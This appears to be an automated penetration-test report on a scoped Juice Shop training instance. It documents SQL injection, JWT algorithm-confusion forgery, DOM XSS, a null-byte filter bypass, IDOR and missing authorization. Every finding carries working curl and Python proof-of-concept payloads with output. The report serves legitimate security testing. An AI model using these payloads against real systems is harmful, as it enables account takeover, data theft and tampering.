# Task #6 — Report

- **Objective:** identify security vulnerabilities in the application, strictly within http://juice:3000.
- **Status:** open
- **Planner rounds:** 14
- **Coverage:** 21/23 in-scope assets (91.3%)
- **Findings:** 10 · **Facts:** 8 · **Assets:** 25

## Objectives

- [ ] identify security vulnerabilities in the application, strictly within http://juice:3000.

## Findings

### #181 — Missing function-level authorization: unauthenticated write access to product catalog (PUT /api/Products/:id), security answers (POST /api/SecurityAnswers) and product reviews (PUT /rest/products/:id/reviews), enabling data tampering and account takeover

- **Severity:** high
- **State:** confirmed
- **From intent:** Confirm and report missing function-level authorization allowing UNAUTHENTICATED (no token) state-changing/admin operations on http://juice:3000 — e.g. PUT /api/Products/:id returning 200 and POST /api/Products 201 with no Authorization header — demonstrating data-integrity/admin-function abuse distinct from the authenticated read-side authz finding, and characterize which write routes (Products, Recycles, SecurityAnswers) are reachable without any credential.

The REST API enforces authentication per-route and omitted it on three state-changing handlers, so an anonymous attacker can modify data that belongs to the store and to other users. Nothing was logged in and no token (not even a valid one) was needed for the calls below.

1) PUT /api/Products/:id accepts unauthenticated writes -> 200 and persists the change (name, description, price, deluxePrice...). The tampered record is immediately served by the public GET /api/Products/:id and the storefront. The handler does not even validate a supplied token: `Authorization: Bearer not.a.token` also returns 200. Impact: catalog/business-integrity tampering (e.g. setting price to 0) and, combined with the client-side rendering of product descriptions via bypassSecurityTrustHtml, a likely unauthenticated stored-XSS vector.
2) POST /api/SecurityAnswers accepts unauthenticated writes -> 201 and stores a hash of the attacker-supplied answer for ANY UserId (only a per-user uniqueness constraint applies; existing users return 400 "UserId must be unique"). Because the password reset endpoint /rest/user/reset-password verifies exactly this answer (and the security question for any email is disclosed unauthenticated by /rest/user/security-question), an anonymous attacker can pre-seed a security answer for any account that lacks one and then reset that account's password -> full account takeover. This was proven end-to-end on an account registered for the test (plant answer -> reset -> login).
3) PUT /rest/products/:id/reviews accepts unauthenticated writes -> 201, storing attacker content with a caller-chosen `author` field that is then returned by the public review listing (forged-review capability).

Authorization inconsistencies observed: POST /api/Products and DELETE /api/Products/:id return 401 without a token (though POST succeeds with any customer-level token, i.e. no role check), GET /api/SecurityAnswers and PUT /api/SecurityAnswers/:id return 401, PATCH /rest/products/reviews returns 401, and POST /api/Recycles, POST /api/Complaints, POST/PUT /api/BasketItems, PUT /api/Users/:id also return 401 - so the defect is specifically the missing authentication middleware on the three write handlers above, not a global bypass.

**PoC:**

```
# All commands are unauthenticated (no Authorization header sent)
# 1. Modify a product in the catalog
curl -s -X PUT http://juice:3000/api/Products/3 -H 'Content-Type: application/json' \
     -d '{"name":"OWNED","description":"tampered","price":0}'
# -> HTTP 200 {"status":"success","data":{"id":3,"name":"OWNED",...,"price":0,...}}
curl -s http://juice:3000/api/Products/3        # public read shows the tampered record
# Ignored credentials:  curl -H 'Authorization: Bearer not.a.token' -X PUT .../api/Products/3 -> 200

# 2. Plant a security answer for an arbitrary user id (201), then take the account over
curl -s -X POST http://juice:3000/api/SecurityAnswers -H 'Content-Type: application/json' \
     -d '{"UserId":33,"SecurityQuestionId":1,"answer":"attackerKnownAnswer"}'
# -> HTTP 201 {"status":"success","data":{"id":30,"UserId":33,"answer":"<sha256>"}}
curl -s -X POST http://juice:3000/rest/user/reset-password -H 'Content-Type: application/json' \
     -d '{"email":"w168noauth@test.local","answer":"attackerKnownAnswer","new":"N3wPass!w168","repeat":"N3wPass!w168"}'
# -> HTTP 200 {"user":{"id":33,...,"password":"143de13166b4cbaafa9623ecb8d94eec",...}}
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
     -d '{"email":"w168noauth@test.local","password":"N3wPass!w168"}'
# -> HTTP 200 {"authentication":{"token":"eyJ0eXAiOiJKV1Qi..."}}

# 3. Post a product review anonymously with an arbitrary author
curl -s -X PUT http://juice:3000/rest/products/1/reviews -H 'Content-Type: application/json' \
     -d '{"message":"fake review","author":"admin@juice-sh.op"}'
# -> HTTP 201 {"status":"success"}  (visible in GET /rest/products/1/reviews)
```

### #178 — UNION-based SQL injection in /rest/products/search allows full database extraction (user hashes, payment cards, security answers) and admin account takeover

- **Severity:** critical
- **State:** confirmed
- **From intent:** Resume and complete the blocked product-search SQL injection test on http://juice:3000 at GET /rest/products/search?q=, using UNION-based payloads to extract the Users table (emails and password hashes) and any other tables, confirming and reporting the injection (distinct from the login-endpoint SQLi), given that intent 141 was only blocked by an environmental WAF issue that fact 156 confirms no longer applies.

The unauthenticated product search endpoint GET http://juice:3000/rest/products/search?q= concatenates the q parameter directly into a Sequelize/SQLite query (SELECT * FROM Products WHERE ((name LIKE '%q%' OR description LIKE '%q%') AND deletedAt IS NULL) ORDER BY name). A single quote produces a verbatim SQLite error (verbose error disclosure), and a UNION SELECT of exactly 10 columns returns attacker rows in the product JSON.

Confirmed impact (all triggered in this run, evidence in fact #176 / intent169/*.json):
1. Full Users table: 33 rows with email, MD5 password hash and role, including 8 admin accounts (admin@juice-sh.op 0192023a7bbd73250516f069df18b500, bjoern.kimminich@gmail.com, support@, J12934@, wurstbrot@, bjoern@) plus deluxe/accounting/customer accounts and usernames.
2. All 6 stored payment cards (PAN, cardholder, expiry), e.g. user 1 "Administrator" 4024007105648108 / 04/2086.
3. 29 SecurityAnswers rows (SHA-256 hashed answers) and the full SecurityQuestions list, enabling offline reset of any seeded account.
4. Complete SQLite schema (22 tables via sqlite_master, incl. Cards, Wallets, PrivacyRequests, Captchas) and Wallets balances.
5. Credential compromise proven: the admin hash equals MD5("admin123") and POST /rest/user/login with admin@juice-sh.op/admin123 returns a genuine RS256 admin JWT (id 1, role admin).

Environmental notes: a WAF layering attacks returns an express 404 "Error: Unexpected path: <url>" for some payload patterns (e.g. the literal word "answer", or "message" together with FROM Complaints); these are bypassable with `SELECT 1,2,3,4,*` padding and group_concat, so filtering is not a control. This injection is independent of the login-endpoint SQLi (email field): it needs no credentials and gives read access to every table.

**PoC:**

```
# 1) confirm injection (verbose SQLite error)
curl -s -G 'http://juice:3000/rest/products/search' --data-urlencode "q=apple'"
#  -> HTTP 500 "Error: SQLITE_ERROR: near "'%'": syntax error"

# 2) confirm 10-column UNION (Products projection)
curl -s -G 'http://juice:3000/rest/products/search' \
  --data-urlencode "q=x')) UNION SELECT 1,2,3,4,5,6,7,8,9,10--"
#  -> 200 {"status":"success","data":[{"id":1,"name":"2","description":"3",...}]}

# 3) dump Users (email / md5 hash / role)
curl -s -G 'http://juice:3000/rest/products/search' \
  --data-urlencode "q=x')) UNION SELECT id,email,password,role,5,6,7,8,9,10 FROM Users--"
#  -> {"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500","price":"admin"} ... 32 rows

# 4) dump payment cards
curl -s -G 'http://juice:3000/rest/products/search' \
  --data-urlencode "q=x')) UNION SELECT UserId,fullName,cardNum,expMonth,expYear,6,7,8,9,10 FROM Cards--"
#  -> {"id":1,"name":"Administrator","description":"4024007105648108","price":4,"deluxePrice":2086} (6 cards)

# 5) dump security answers (the literal word "answer" is WAF-filtered; pad with constants + *)
curl -s -G 'http://juice:3000/rest/products/search' \
  --data-urlencode "q=x')) UNION SELECT 1,2,3,4,* FROM SecurityAnswers--"
#  -> 29 rows; admin (UserId 1, question 2) answer hash db8b1e81c9a3e9ed03ae162f3197209977bc68c5b095c6ed4d163baa653f48a0

# 6) schema listing / other tables
curl -s -G 'http://juice:3000/rest/products/search' \
  --data-urlencode "q=x')) UNION SELECT 1,group_concat(name||': '||sql,' ~ '),3,4,5,6,7,8,9,10 FROM sqlite_master WHERE type='table'--"

# 7) prove credential compromise from dumped hash
echo -n admin123 | md5sum                      # 0192023a7bbd73250516f069df18b500 = admin hash
curl -s -X POST http://juice:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}'
#  -> 200 with RS256 JWT, payload {"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"}}
```

### #173 — DOM-based Cross-Site Scripting in product search (#/search?q=) via bypassSecurityTrustHtml + [innerHTML]

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test cross-site scripting on http://juice:3000 across the product search (/rest/products/search?q=), the review author/message fields (/rest/products/{id}/reviews), and the track-result DOM sink (#/track-result), confirming and reporting any reflected, stored, or DOM XSS.

The Angular search component reads the URL query parameter q (route.snapshot.queryParams.q), trims it, and assigns it to searchValue through DomSanitizer.bypassSecurityTrustHtml(); the template binds that value with [innerHTML] on <span id="searchValue">. A crafted #/search?q=<iframe src="javascript:alert(`xss`)"> therefore injects live markup/JS. No Content-Security-Policy is returned on the HTML document (only X-Content-Type-Options: nosniff, X-Frame-Options: SAMEORIGIN, Feature-Policy: payment 'self').

Evidence chain collected in this run:
- main.js (1,242,633 B, HTTP 200) contains: `filterTable(){let t=this.route.snapshot.queryParams.q;t?(t=t.trim(),...this.searchValue=this.sanitizer.bypassSecurityTrustHtml(t),...` and the component consts `[`id`,`searchValue`,3,`innerHTML`]`, rendered by `ny('innerHTML',t.searchValue,Zw)`.
- Server-side confirmation via the app's own unauthenticated Socket.IO verification event that this code path emits right before setting the sink: `42["verifyLocalXssChallenge","<iframe src=\"javascript:alert(`xss`)\">"]` -> `42["challenge solved",{"key":"localXssChallenge","name":"DOM XSS","flag":"4a31a4fe0954199566e360a873802bf64d0d0a84",...}]`; the SoundCloud bonus payload likewise solved `xssBonusChallenge`. /api/Challenges reports localXssChallenge=true, xssBonusChallenge=true.
- The payload is not reflected server-side: GET /rest/products/search?q=<payload> -> 200 application/json `{"status":"success","data":[]}`; GET /search?q=<payload> -> the 9,984-byte SPA index with zero payload occurrences, so this is a pure client-side (DOM) issue.
Note on verification depth: no headless browser (or node) exists in this environment, so JS execution was not captured visually; it is established by the unescaped innerHTML sink in the served bundle plus the application's own server-side acceptance of that exact payload as the DOM XSS solution.

Out of scope but noted for the planner: product `description` is also rendered through bypassSecurityTrustHtml on the search grid and product-details page (persisted XSS if product data is writable), feedback `comment`, admin user-table `email`/`lastLoginIp` are rendered the same way, and the review message/author fields store raw HTML but are rendered as plain text (no stored XSS there).

**PoC:**

```
1) Target URL (send to any victim logged in or not):
http://juice:3000/#/search?q=%3Ciframe%20src%3D%22javascript%3Aalert(%60xss%60)%22%3E
   i.e. #/search?q=<iframe src="javascript:alert(`xss`)">

2) Why it fires (code served to every visitor in http://juice:3000/main.js):
   filterTable(){ let t = this.route.snapshot.queryParams.q;
                  ...
                  this.searchValue = this.sanitizer.bypassSecurityTrustHtml(t); ...
   template consts: [ ... [`id`,`searchValue`,3,`innerHTML`] ... ]
   => <span id="searchValue" [innerHTML]="searchValue">  with DomSanitizer trust bypassed and no CSP on the document.

3) Reproduce server-side confirmation (the app's own XSS verification channel, which the search component calls with the same value):
curl -s 'http://juice:3000/socket.io/?EIO=4&transport=polling'            # -> 0{"sid":"<SID>",...}
curl -s -X POST "http://juice:3000/socket.io/?EIO=4&transport=polling&sid=<SID>" -d '40'                    # namespace connect -> ok
curl -s "http://juice:3000/socket.io/?EIO=4&transport=polling&sid=<SID>"                                      # -> 40{"sid":"..."}
curl -s -X POST "http://juice:3000/socket.io/?EIO=4&transport=polling&sid=<SID>" \
  --data-binary '42["verifyLocalXssChallenge","<iframe src=\"javascript:alert(`xss`)\">"]'
curl -s "http://juice:3000/socket.io/?EIO=4&transport=polling&sid=<SID>"
  -> 42["challenge solved",{"key":"localXssChallenge","name":"DOM XSS","challenge":"DOM XSS (Perform a DOM XSS attack with <iframe src=\"javascript:alert(`xss`)\">.)","flag":"4a31a4fe0954199566e360a873802bf64d0d0a84",...}]
Re-emitting with the SoundCloud bonus payload marks xssBonusChallenge solved too; GET http://juice:3000/api/Challenges shows localXssChallenge and xssBonusChallenge solved=true.

4) Impact: arbitrary JS runs in the origin of the shop for any victim who opens the crafted link (search links/phishing); the JWT is stored in localStorage and can be exfiltrated, enabling account takeover (admin token => full admin API access). No CSP, no sanitization, DOM-only (payload never sent to the server), so server-side filters/WAF cannot see it.
```

### #163 — Unauthenticated /rest/memories leaks full User records incl. admin MD5 password hash, role and deluxe tokens

- **Severity:** high
- **State:** confirmed
- **From intent:** Confirm and report sensitive data exposure on http://juice:3000 where the unauthenticated /rest/memories endpoint returns nested User records including admin email, MD5 password hash and role, and verify the leaked admin hash can be cracked/reused to demonstrate credential compromise.

GET http://juice:3000/rest/memories requires no authentication (no Authorization header) and returns HTTP 200 with the image-memory feed. Each memory embeds a complete nested `User` object via the Sequelize association, exposing every column of the Users table instead of only the poster's public display name: id, username, email, password (unsalted MD5), role, deluxeToken, lastLoginIp, profileImage, totpSecret, isActive, createdAt/updatedAt/deletedAt.

4 distinct accounts are leaked across the 10 memories, including an administrator:
- id 4, bjoern.kimminich@gmail.com, role **admin**, MD5 6edd9d726cbdc873c539e41ae8757b8c (appears twice: memories 2 and 3)
- id 13, bjoern@owasp.org, role deluxe, MD5 9283f1b2e9669749081963be0462e466, deluxeToken efe2f1599e2d93440d5243a1ffaf5a413b70cf3ac97156bd6fab9b5ddfcbe0e4
- id 21, ethereum@juice-sh.op, role deluxe, MD5 2c17c6393771ee3048ae34d6b380c5ec, deluxeToken b49b30b294d8c76f5a34fc243b9b9cccb057b3f675b07a5782276a547957f8ff
- id 18, john@juice-sh.op, MD5 00479e957b6b42c459ee5746478e4d45
- id 19, emma@juice-sh.op, MD5 402f1c4a75e316afec5a6ea63147f739

Contrast proving this is a genuine authorization failure rather than an open API: GET /api/Users without a token returns 401 "No Authorization header was found", yet /rest/memories serves the same Users-table columns anonymously.

Impact: possession of an admin's unsalted MD5 hash enables offline cracking and subsequent full administrative login; the deluxe tokens allow impersonating deluxe members; totpSecret/lastLoginIp leak further PII. Because the hash is unsalted MD5 (fast), any weak password is trivially recoverable and would be reusable against POST /rest/user/login, which returns a full RS256 admin JWT (bid 1).

**PoC:**

```
# Unauthenticated request, no cookies, no token
curl -s http://juice:3000/rest/memories | python3 -c "import sys,json; d=json.load(sys.stdin); [print(m['User']['id'], m['User']['email'], m['User']['role'], m['User']['password']) for m in d['data']]"

4 bjoern.kimminich@gmail.com admin 6edd9d726cbdc873c539e41ae8757b8c
13 bjoern@owasp.org deluxe 9283f1b2e9669749081963be0462e466
21 ethereum@juice-sh.op deluxe 2c17c6393771ee3048ae34d6b380c5ec
18 john@juice-sh.op customer 00479e957b6b42c459ee5746478e4d45
19 emma@juice-sh.op customer 402f1c4a75e316afec5a6ea63147f739

# Same data requires auth elsewhere:
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/api/Users   # 401 No Authorization header was found
```

### #161 — JWT forgery via HS256 algorithm confusion using exposed /encryptionkeys/jwt.pub public key (arbitrary admin identity accepted)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Attempt JWT forgery on http://juice:3000 using the exposed /encryptionkeys/jwt.pub RSA public key (HS256 algorithm-confusion) to mint an admin token and confirm privilege escalation against admin endpoints.

The app's JWT signing/verification public key is downloadable unauthenticated at http://juice:3000/encryptionkeys/jwt.pub (248-byte PEM, 200 OK, CORS *). That same PEM string is accepted by the application's auth middleware as an HMAC-SHA256 secret: a token with header {"typ":"JWT","alg":"HS256"} and an attacker-chosen payload signed with HMAC-SHA256 over the raw public-key bytes is accepted as a valid session. The exact bytes matter (PEM as served, with trailing newline) — CRLF-normalised key gives "invalid signature", proving genuine HMAC verification with the public key material rather than a decode-only fallback. The key is the real server key: a legitimately issued RS256 token (from the /rest/user/login SQLi bypass, evidence #3135) verifies against jwt.pub with RSASSA-PKCS1-v1_5/SHA-256. Forged tokens also work with "alg":"none".\n\nObserved impact: forged token claiming {"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1} is accepted on authenticated endpoints that return 401 without a token: GET /api/Users (full user list: id, e-mail, role, deluxeToken, lastLoginIp), GET /rest/user/authentication-details (all users incl. masked password hashes), GET /api/Cards, /api/BasketItems, /api/Complaints, GET /rest/basket/1 (basket owned by UserId 1 = admin), POST /api/Products (201), POST /api/Recycles (201), POST /api/PrivacyRequests (201). Tampering with the forged signature returns 401 "invalid signature", confirming the signature is actually evaluated. Caveat: this build enforces no role separation on those routes (a legitimate customer RS256 token also gets 200 on /api/Users and /rest/user/authentication-details), so the escalation is demonstrated as full authentication with a fully attacker-controlled identity/role claim rather than as a customer-vs-admin 403 difference. Some other routes (/api/SecurityAnswers, /api/PrivacyRequests GET) reject HS256 forged tokens, but they also reject even a valid RS256 admin token with "error:1E08010C:DECODER routines::unsupported", i.e. a separate broken-verification defect. Artifacts: intent143/jwt.pub, intent143/forge.py, intent143/matrix.py, intent143/verify2.py, intent143/poc.sh. Side effects from probing: registered test user jwtf143@test.local (id 27, basket 7) and created/deleted-nothing test rows product id 57 (updated), products 58-60, complaints/recycles/privacy-request rows created during the authz matrix.

**PoC:**

```
curl -s http://juice:3000/encryptionkeys/jwt.pub -o jwt.pub
# forge HS256 token using the PEM bytes as the HMAC key (python):
python3 - <<'PY'
import base64,hashlib,hmac,json
pub=open('jwt.pub','rb').read()
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b'=')
p={"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"},"bid":1,"iat":1792896445}
h=b(json.dumps({"typ":"JWT","alg":"HS256"},separators=(',',':')).encode());q=b(json.dumps(p,separators=(',',':')).encode())
m=h+b'.'+q;print((m+b'.'+b(b'')[:0]+b(hmac.new(pub,m,hashlib.sha256).digest())).decode())
PY
# submit it:
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/api/Users                                   # 401 (no token)
curl -s -w '\nHTTP:%{http_code}\n' -H "Authorization: Bearer <FORGED_TOKEN>" http://juice:3000/api/Users  # 200 + full user table
curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer <FORGED_TOKEN>" http://juice:3000/rest/user/authentication-details  # 200
curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer <FORGED_TOKEN>" http://juice:3000/rest/basket/1                       # 200, admin's basket
# control: same forged token with one signature char changed -> {"error":{"message":"invalid signature"}} 401
# control: HS256 signed with the PEM CRLF-normalised -> 401 invalid signature (proves exact public-key bytes are the HMAC secret)
```

### #159 — Sensitive file exposure in /ftp/ via directory listing and double-encoded null-byte extension-filter bypass

- **Severity:** high
- **State:** confirmed
- **From intent:** Exploit file handling on http://juice:3000 by retrieving sensitive files from the exposed /ftp/ directory (e.g. package.json.bak, coupons_2013.md.bak, encrypt.pyc, incident-support.kdbx) via the double-encoded null-byte extension-filter bypass and testing the unvalidated /file-upload endpoint for arbitrary upload/disclosure, reporting confirmed file-exposure/upload vulnerabilities.

The /ftp/ directory is served by express serve-index and exposes a full directory listing of internal files. Its fileServer.js verify() gate only permits .md and .pdf files (403 "Only .md and .pdf files are allowed!"), but a double-URL-encoded null byte followed by an allowed suffix (`<file>%2500.md`) passes the suffix check while the OS truncates at the null byte and returns the real file. This lets an unauthenticated attacker download every otherwise-blocked file: source manifest (package.json.bak / package-lock.json.bak, Juice Shop v6.2.0-SNAPSHOT, deps express ~4.16, jsonwebtoken ~8, sequelize ~4), coupon codes (coupons_2013.md.bak), Python bytecode containing the encryption key/IV for announcement_encrypted.md (encrypt.pyc), a SIEM detection-rules file (suspicious_errors.yml) and an easter-egg hint (eastere.gg). Additionally incident-support.kdbx (a real KeePass password database, magic 03 d9 a2 9a) is downloadable directly without any bypass. Path traversal outside /ftp/ was attempted (../package.json%2500.md normalizes to the SPA; ..%2fpackage.json%2500.md → 403 ForbiddenError) and did not yield arbitrary file read. The unauthenticated /file-upload endpoint was also tested: it returns 204 for arbitrary extensions without auth, returns 410 "B2B customer complaints via file upload have been deprecated for security reasons" for .xml, accepts traversal-style filenames without error, but uploaded files could not be retrieved from /ftp/, /file-upload/<name>, /assets/public/, /uploads/ or the quarantine folder, so the upload feature appears deprecated/non-persisting and no upload-based impact was confirmed.

**PoC:**

```
curl -s http://juice:3000/ftp/            # 200 directory listing (package.json.bak, encrypt.pyc, incident-support.kdbx, coupons_2013.md.bak, suspicious_errors.yml, eastere.gg, announcement_encrypted.md, ...)
curl -s -o /dev/null -w '%{http_code}\n' http://juice:3000/ftp/package.json.bak              # 403 "Only .md and .pdf files are allowed!"
curl -s http://juice:3000/ftp/package.json.bak%2500.md                                        # 200 -> full package.json source
curl -s http://juice:3000/ftp/encrypt.pyc%2500.md                                             # 200 -> python bytecode with crypto key
curl -s http://juice:3000/ftp/coupons_2013.md.bak%2500.md                                     # 200 -> coupon codes
curl -s http://juice:3000/ftp/incident-support.kdbx                                           # 200 -> KeePass DB (magic 03 d9 a2 9a)
curl -s -o /dev/null -w '%{http_code}\n' -F 'file=@x.html' http://juice:3000/file-upload       # 204 (unauth, any extension) but file not retrievable
```

### #155 — SQL injection in /rest/user/login enables authentication bypass and admin account takeover

- **Severity:** critical
- **State:** confirmed
- **From intent:** Resume the blocked SQL-injection auth-bypass test at http://juice:3000/rest/user/login (email/password fields), attempting to log in as admin without credentials and confirming access to admin-only REST endpoints, then report the auth bypass and admin-token access as a finding.

The login handler concatenates the JSON "email" field into its SQL query, so a quote-terminated payload drops the password predicate. Tested on http://juice:3000 (Juice Shop 20.3.0):
- Boolean payload "' OR 1=1--" returns the first user row (admin, id=1) and a signed RS256 JWT with role=admin, with no knowledge of the password.
- Payload "admin@juice-sh.op'--" (or any other account's email + "'--") mints a valid session for that exact account: jim@juice-sh.op -> id=2 customer; ciso@juice-sh.op -> id=5 deluxe. Full arbitrary account takeover.
- "' OR 1=2--" returns 401 while a lone "'" produces HTTP 500, confirming genuine SQL injection rather than a logic quirk.
The issued admin token carries the admin's MD5 password hash and, when used as a bearer token, grants the admin user directory (/rest/user/authentication-details: 27 records with email, role, lastLoginIp, totpSecret; /api/Users: 27 accounts) and the admin basket (/rest/basket/1), both of which are 401 without a token. Impact: complete authentication bypass and administrative data compromise.

**PoC:**

```
1) Obtain admin JWT without credentials:
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' \
  --data '{"email":"'"'"' OR 1=1--","password":"x"}'
-> HTTP 200 {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIiwi...","bid":1,"umail":"admin@juice-sh.op"}}

2) Alternative targeted bypass for any account (no password needed):
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' --data '{"email":"admin@juice-sh.op'"'"'--","password":"wrongpass"}' -> 200 admin JWT

3) Use the token to reach admin-only data:
curl -s http://juice:3000/rest/user/authentication-details -H "Authorization: Bearer $ADMIN_JWT" -> 200, 27 user records (incl. role, totpSecret, lastLoginIp)
curl -s http://juice:3000/api/Users -H "Authorization: Bearer $ADMIN_JWT" -> 200, 27 accounts

Controls: email "' OR 1=2--" -> 401 "Invalid email or password."; email "'" -> HTTP 500 SQL error page; no-auth /rest/user/authentication-details -> 401.
```

### #148 — Broken function-level authorization: customer JWT can read /rest/user/authentication-details and the full /api/Users directory

- **Severity:** medium
- **State:** confirmed
- **From intent:** Probe broken object-level authorization/IDOR on http://juice:3000 REST endpoints such as /rest/basket/{id}, /rest/track-order/{id}, /rest/user and review/basket-item modification to access another user's data and orders.

The admin-only endpoint GET /rest/user/authentication-details is reachable with an ordinary customer JWT and returns all 24 user records including id, username, email, role, lastLoginIp, totpSecret field and a masked password value, plus lastLoginTime. Similarly, /api/Users and /api/Users/1 are readable by a customer and disclose the full user directory (admin@juice-sh.op, jim@juice-sh.op, bender@juice-sh.op, bjoern.kimminich@gmail.com, roles). /api/Feedbacks and /api/Complaints also expose other users' feedback/complaints together with their UserId. This gives a low-privilege user a complete account/target inventory; combined with the auth SQLi and/or JWT forgery work it materially aids privilege escalation. Note: PUT /api/Users/{id} and PUT /api/Feedbacks/{id} return 401 UnauthorizedError "error:1E08010C:DECODER routines::unsupported" with the same customer JWT, i.e. those write routes appear to use a different/broken token verification path (possible extra JWT handling weakness worth independent review).

**PoC:**

```
T=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"idor1@test.local","password":"Test1234!"}' | jq -r .authentication.token)
curl -s http://juice:3000/rest/user/authentication-details -H "Authorization: Bearer $T" | head -c 400
# -> 200 {"status":"success","data":[{"id":1,"email":"admin@juice-sh.op","password":"****...","role":"admin",...,"totpSecret":""},...]}  (24 users)
curl -s 'http://juice:3000/api/Users?limit=3' -H "Authorization: Bearer $T"
# -> 200 all users with emails and roles
```

### #147 — Broken object-level authorization (IDOR) on /rest/basket/{id} and /api/BasketItems/{id}: any customer reads and modifies other users' baskets

- **Severity:** high
- **State:** confirmed
- **From intent:** Probe broken object-level authorization/IDOR on http://juice:3000 REST endpoints such as /rest/basket/{id}, /rest/track-order/{id}, /rest/user and review/basket-item modification to access another user's data and orders.

A self-registered customer account (id=25, basket bid=6, idor1@test.local) authenticated with its own JWT can read any basket by numeric id and modify basket items belonging to other users, because the API derives object ownership from the URL id instead of the JWT subject. GET /rest/basket/1 returned UserId=1 (admin) basket with its products/BasketItems; baskets 1-5 (UserId 1, 2, 3, 11, 16) all readable. GET /api/BasketItems?limit=5 lists every user's basket items (BasketId 1..5 with quantities). Write BOLA confirmed: PUT /api/BasketItems/1 {"quantity":5} returned 200 success on admin's item and the change was verified by re-reading /rest/basket/1 (quantity changed 2->5); it was reverted to 2 afterwards. Adding products to another basket via POST /api/BasketItems with BasketId:1 is rejected ("Invalid BasketId"), but existing item update by id is not scoped.

**PoC:**

```
T=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"idor1@test.local","password":"Test1234!"}' | jq -r .authentication.token)
curl -s http://juice:3000/rest/basket/1 -H "Authorization: Bearer $T"
# -> HTTP/1.1 200 OK  {"status":"success","data":{"id":1,"UserId":1,...Products:[{...BasketItem:{id:1,quantity:2}}]}}
curl -s -X PUT http://juice:3000/api/BasketItems/1 -H "Authorization: Bearer $T" -H 'Content-Type: application/json' -d '{"quantity":5}'
# -> 200 {"status":"success","data":{"BasketId":1,"id":1,"quantity":5,...}}
curl -s http://juice:3000/rest/basket/1 -H "Authorization: Bearer $T"   # quantity now 5 for admin's item
```

### #146 — Unauthenticated IDOR in /rest/track-order/{orderId}: any anonymous user can retrieve another user's order details

- **Severity:** medium
- **State:** confirmed
- **From intent:** Probe broken object-level authorization/IDOR on http://juice:3000 REST endpoints such as /rest/basket/{id}, /rest/track-order/{id}, /rest/user and review/basket-item modification to access another user's data and orders.

GET /rest/track-order/{orderId} requires no authentication and performs no ownership check: with no JWT and no session, requesting admin's order id 5267-885f58213ac9b704 returned the full order (masked email *dm*n@j**c*-sh.*p, line items, quantities, prices, totalPrice 8.96, eta, internal _id). A second admin order 5267-4b4a5a125ebfeab6 was also retrievable while authenticated as an unrelated customer. Order ids use a constant "5267-" prefix plus a 64-bit hex suffix, so the exposure is bounded by id secrecy, but any leaked/referenced order id grants sensitive order data to anyone.

**PoC:**

```
curl -s http://juice:3000/rest/track-order/5267-885f58213ac9b704
# -> HTTP/1.1 200 OK {"status":"success","data":[{"orderId":"5267-885f58213ac9b704","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"products":[...],"eta":"2","_id":"wCW5pMQZGt9yKAFyz"}]}
curl -s http://juice:3000/rest/track-order/5267-4b4a5a125ebfeab6 -H "Authorization: Bearer <customer JWT>"  # also 200, other user's order
```


## Facts

- **#180** (observed) Missing function-level authorization on http://juice:3000 lets UNAUTHENTICATED clients perform state-changing writes: PUT /api/Products/:id returns 200 and persists catalog changes (even with a bogus Bearer token), POST /api/SecurityAnswers returns 201 for an arbitrary UserId (which then drives /rest/user/reset-password to a full credential takeover, proven end-to-end), and PUT /rest/products/:id/reviews returns 201 storing an attacker-authored review — while sibling routes (POST/DELETE /api/Products, POST /api/Recycles, POST /api/Complaints, POST /api/BasketItems, PUT /api/SecurityAnswers/:id, POST /api/Feedbacks) correctly return 401 without a token.
- **#177** (observed) Unauthenticated GET http://juice:3000/rest/memories leaks 5 complete Users-table rows (incl. admin id 4 bjoern.kimminich@gmail.com role=admin, MD5 6edd9d726cbdc873c539e41ae8757b8c) and the leaked unsalted MD5 hashes are practically crackable and reusable — ethereum@juice-sh.op's hash cracked to "private", which authenticated successfully and yielded a valid deluxe JWT.
- **#176** (observed) UNION-based SQL injection in GET http://juice:3000/rest/products/search?q= was successfully triggered (no WAF block) and used to dump the entire Users table (33 rows: emails, MD5 password hashes, roles incl. 8 admins), all 6 stored payment card numbers, 29 hashed security answers, the 14 security questions, the full SQLite schema (22 tables incl. SecurityAnswers/Wallets/Captchas), and wallet data, with the admin hash 0192023a7bbd73250516f069df18b500 cracking to md5("admin123") and authenticating to a real admin JWT.
- **#171** (observed) Confirmed DOM XSS in the Juice Shop product search: the client route #/search?q= feeds the URL parameter unsanitized into bypassSecurityTrustHtml()/[innerHTML] on #searchValue (no CSP), confirmed server-side through the app's own unauthenticated Socket.IO verifyLocalXssChallenge channel which marked the DOM XSS and Bonus Payload challenges solved with payload <iframe src="javascript:alert(`xss`)">; meanwhile the review message/author fields store raw HTML but are rendered as text (no stored XSS), and the track-result #/track-result DOM sink is unreachable because /rest/track-order strips all non-[A-Za-z0-9_-] characters from the echoed id and real order ids are server-generated hex.
- **#162** (observed) JWT forgery via algorithm confusion is confirmed on juice:3000: an HS256 token signed with the exposed /encryptionkeys/jwt.pub RSA public key (raw PEM bytes as HMAC secret) is accepted as a valid session and grants authenticated access to admin-owned data, while tampered or CRLF-key variants are rejected with "invalid signature"; "alg":"none" tokens are also accepted.
